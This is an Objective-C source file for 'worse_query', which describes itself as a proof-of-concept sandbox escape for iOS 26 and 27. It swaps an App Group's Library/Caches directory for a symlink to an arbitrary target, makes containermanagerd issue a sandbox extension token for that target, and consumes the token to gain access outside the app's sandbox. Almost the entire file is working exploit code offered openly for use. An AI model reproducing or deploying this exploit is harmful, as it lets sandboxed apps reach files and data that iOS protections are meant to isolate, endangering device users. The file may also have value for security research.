//
//  worse_query.m
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <sys/file.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <limits.h>
#include <string.h>
#include <stdio.h>
#include "worse_query.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// Remove symlink and recreate Caches directory
static void clean_symlink(NSString *group) {
    if (group != NULL) {
        NSFileManager *files = [NSFileManager defaultManager];
        NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
        if (groupRoot) {
            NSURL *caches = [groupRoot URLByAppendingPathComponent: @"Library/Caches"];
            [files removeItemAtURL: caches error: nil];
            [files createDirectoryAtURL: caches withIntermediateDirectories: false attributes: nil error: nil];
        }
    }
    return;
}


// LiveContainer may return a stand-in App Group path through NSFileManager.
// Ask containerd for the real Library/Caches path that its access token covers.
static NSString *wq_group_caches_path(NSString *group, bool alt_flags) {
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return nil;
    typedef void *(*create_fn)(void);
    typedef void (*set_u64_fn)(void *, uint64_t);
    typedef void (*set_ids_fn)(void *, xpc_object_t);
    typedef void *(*result_fn)(void *);
    typedef void (*free_fn)(void *);
    typedef char *(*copy_token_fn)(void *);
    create_fn create = (create_fn)dlsym(mgr, "container_query_create");
    set_u64_fn set_class = (set_u64_fn)dlsym(mgr, "container_query_set_class");
    set_ids_fn set_groups = (set_ids_fn)dlsym(mgr, "container_query_set_group_identifiers");
    set_u64_fn set_flags = (set_u64_fn)dlsym(mgr, "container_query_operation_set_flags");
    set_u64_fn set_part = (set_u64_fn)dlsym(mgr, "container_query_operation_set_part");
    result_fn get_result = (result_fn)dlsym(mgr, "container_query_get_single_result");
    free_fn free_query = (free_fn)dlsym(mgr, "container_query_free");
    copy_token_fn copy_token = (copy_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    NSString *path = nil;
    if (create && set_class && set_groups && set_flags && set_part && get_result && free_query && copy_token) {
        void *query = create();
        if (query) {
            set_class(query, 7);
            set_groups(query, xpc_string_create(group.UTF8String));
            set_part(query, 3);
            set_flags(query, alt_flags ? 0x0000000800000000ULL : 0x0000008000000000ULL);
            void *result = get_result(query);
            char *token = result ? copy_token(result) : NULL;
            if (token) {
                NSString *token_text = [NSString stringWithUTF8String:token];
                NSRange last_separator = [token_text rangeOfString:@";" options:NSBackwardsSearch];
                if (last_separator.location != NSNotFound) path = [token_text substringFromIndex:NSMaxRange(last_separator)];
                free(token);
            }
            free_query(query);
        }
    }
    dlclose(mgr);
    NSString *canonical = [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
    NSString *group_root = canonical.stringByDeletingLastPathComponent.stringByDeletingLastPathComponent;
    if (![canonical hasSuffix:@"/Library/Caches"] ||
        ![group_root.stringByDeletingLastPathComponent isEqualToString:@"/private/var/mobile/Containers/Shared/AppGroup"]) return nil;
    return canonical;
}

// LiveContainer guest entitlements are not process entitlements. Read the
// host process's authorized groups and choose one with a real container path.
NSString *worse_query_resolve_app_group(void) {
    typedef void *(*task_create_fn)(CFAllocatorRef);
    typedef CFTypeRef (*task_entitlement_fn)(void *, CFStringRef, CFErrorRef *);
    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW | RTLD_LOCAL);
    if (!security) return nil;
    task_create_fn create_task = (task_create_fn)dlsym(security, "SecTaskCreateFromSelf");
    task_entitlement_fn copy_entitlement = (task_entitlement_fn)dlsym(security, "SecTaskCopyValueForEntitlement");
    if (!create_task || !copy_entitlement) { dlclose(security); return nil; }
    void *task = create_task(kCFAllocatorDefault);
    if (!task) { dlclose(security); return nil; }
    CFTypeRef value = copy_entitlement(task, CFSTR("com.apple.security.application-groups"), NULL);
    CFRelease(task);
    dlclose(security);
    if (!value) return nil;
    id groupsValue = CFBridgingRelease(value);
    if (![groupsValue isKindOfClass:NSArray.class]) return nil;
    NSArray *groups = (NSArray *)groupsValue;
    NSString *fallback = nil;
    for (id candidate in groups) {
        if (![candidate isKindOfClass:NSString.class]) continue;
        NSString *group = (NSString *)candidate;
        NSString *path = wq_group_caches_path(group, false);
        if (!path) path = wq_group_caches_path(group, true);
        struct stat st;
        if (!path || lstat(path.stringByDeletingLastPathComponent.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) continue;
        if (!fallback) fallback = group;
        NSURL *reported = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
        NSString *reported_path = reported.path;
        NSString *canonical_reported = [reported_path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:reported_path] : reported_path;
        NSString *canonical_path = [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
        if (reported_path.length && [canonical_reported isEqualToString:canonical_path]) return group;
    }
    return fallback;
}

// Preserve the shared LiveContainer cache directory and serialize with other
// worse_query clients. A leftover saved directory is restored before swapping.
static BOOL wq_begin_livecontainer_cache_swap(NSString *caches, NSString *target, NSString **saved_out, int *lock_out) {
    NSString *library = caches.stringByDeletingLastPathComponent;
    NSString *lock_path = [library stringByAppendingPathComponent:@".wq-caches-lock"];
    NSString *saved = [library stringByAppendingPathComponent:@".worse-poster-caches-preserved"];
    NSString *other_saved = [library stringByAppendingPathComponent:@".wq-caches-preserved"];
    NSString *other_marker = [library stringByAppendingPathComponent:@".wq-caches-swap.plist"];
    [NSFileManager.defaultManager createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:nil];
    int lock = open(lock_path.fileSystemRepresentation, O_CREAT | O_RDWR, 0600);
    if (lock < 0 || flock(lock, LOCK_EX) != 0) {
        if (lock >= 0) close(lock);
        return NO;
    }
    struct stat st;
    // Do not interfere with an interrupted WQ Files cache swap in this shared group.
    if (lstat(other_saved.fileSystemRepresentation, &st) == 0 ||
        lstat(other_marker.fileSystemRepresentation, &st) == 0) {
        flock(lock, LOCK_UN); close(lock); return NO;
    }
    if (lstat(saved.fileSystemRepresentation, &st) == 0) {
        if (lstat(caches.fileSystemRepresentation, &st) == 0) {
            if (!S_ISLNK(st.st_mode) || unlink(caches.fileSystemRepresentation) != 0) {
                flock(lock, LOCK_UN); close(lock); return NO;
            }
        } else if (errno != ENOENT) {
            flock(lock, LOCK_UN); close(lock); return NO;
        }
        if (rename(saved.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
            flock(lock, LOCK_UN); close(lock); return NO;
        }
    } else if (errno != ENOENT) {
        flock(lock, LOCK_UN); close(lock); return NO;
    }
    if (lstat(caches.fileSystemRepresentation, &st) != 0) {
        if (errno != ENOENT || mkdir(caches.fileSystemRepresentation, 0755) != 0 ||
            lstat(caches.fileSystemRepresentation, &st) != 0) {
            flock(lock, LOCK_UN); close(lock); return NO;
        }
    }
    if (!S_ISDIR(st.st_mode) || rename(caches.fileSystemRepresentation, saved.fileSystemRepresentation) != 0) {
        flock(lock, LOCK_UN); close(lock); return NO;
    }
    if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        rename(saved.fileSystemRepresentation, caches.fileSystemRepresentation);
        flock(lock, LOCK_UN); close(lock); return NO;
    }
    *saved_out = saved;
    *lock_out = lock;
    return YES;
}

static void wq_end_livecontainer_cache_swap(NSString *caches, NSString *saved, NSString *target, int lock) {
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        char link[PATH_MAX];
        ssize_t n = readlink(caches.fileSystemRepresentation, link, sizeof(link) - 1);
        if (n > 0) {
            link[n] = '\0';
            if (strcmp(link, target.fileSystemRepresentation) == 0) unlink(caches.fileSystemRepresentation);
        }
    }
    if (lstat(saved.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode) &&
        lstat(caches.fileSystemRepresentation, &st) != 0 && errno == ENOENT) {
        rename(saved.fileSystemRepresentation, caches.fileSystemRepresentation);
    }
    flock(lock, LOCK_UN);
    close(lock);
}

// So, who's ready for round two?
int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    // Check if the target exists
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255; // Nothing exists at this path, and create_dir is false
    }
    
    // LiveContainer's NSFileManager hook can return a stand-in; use containerd's
    // real group path and preserve the shared Caches directory during the swap.
    NSFileManager *files = [NSFileManager defaultManager];
    BOOL liveContainer = getenv("LC_HOME_PATH") != NULL;
    NSString *caches = nil;
    NSString *savedCaches = nil;
    int cacheLock = -1;
    if (liveContainer) {
        caches = wq_group_caches_path(group, alt_flags);
        if (!caches) return -4;
    } else {
        NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
        if (!groupRoot) return -1;
        caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];
    }

    // Resolve functions
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2; // dlopen failed?
    
    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2; // Failed to resolve a function (unsupported OS)
    }
    
    // Create query
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3; // Failed to create query
    }
    
    // Set up query
    xpc_object_t identifier;
    query_set_class(query, 7); // We're only using class 7 here (appGroup), which goes to containermanagerd
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3); // The query's part sets our base path, part 3 is Library/Caches
    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL); // Accessing App Group containers on iOS 26.x needs different flags, for whatever reason
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }
    
    // Set up the symlink only after all required functions and the query exist.
    if (liveContainer) {
        if (!wq_begin_livecontainer_cache_swap(caches, target, &savedCaches, &cacheLock)) {
            query_free(query);
            dlclose(mgr);
            return -4;
        }
    } else {
        [files removeItemAtPath: caches error: nil];
        if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
            query_free(query);
            dlclose(mgr);
            return -4;
        }
    }
    
    // Send our query over
    void *result = query_get_single_result(query);
    if (!result) {
        query_free(query);
        dlclose(mgr);
        if (liveContainer) wq_end_livecontainer_cache_swap(caches, savedCaches, target, cacheLock); else clean_symlink(group);
        return -5; // Query rejected by containermanagerd
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        dlclose(mgr);
        if (liveContainer) wq_end_livecontainer_cache_swap(caches, savedCaches, target, cacheLock); else clean_symlink(group);
        return -6; // Kernel refused to issue a sandbox extension
    }
    
    // Consume sandbox extension and clean up
    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    dlclose(mgr);
    if (liveContainer) wq_end_livecontainer_cache_swap(caches, savedCaches, target, cacheLock); else clean_symlink(group);
    
    return handle;
}

// You should probably call this when you're done
void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}
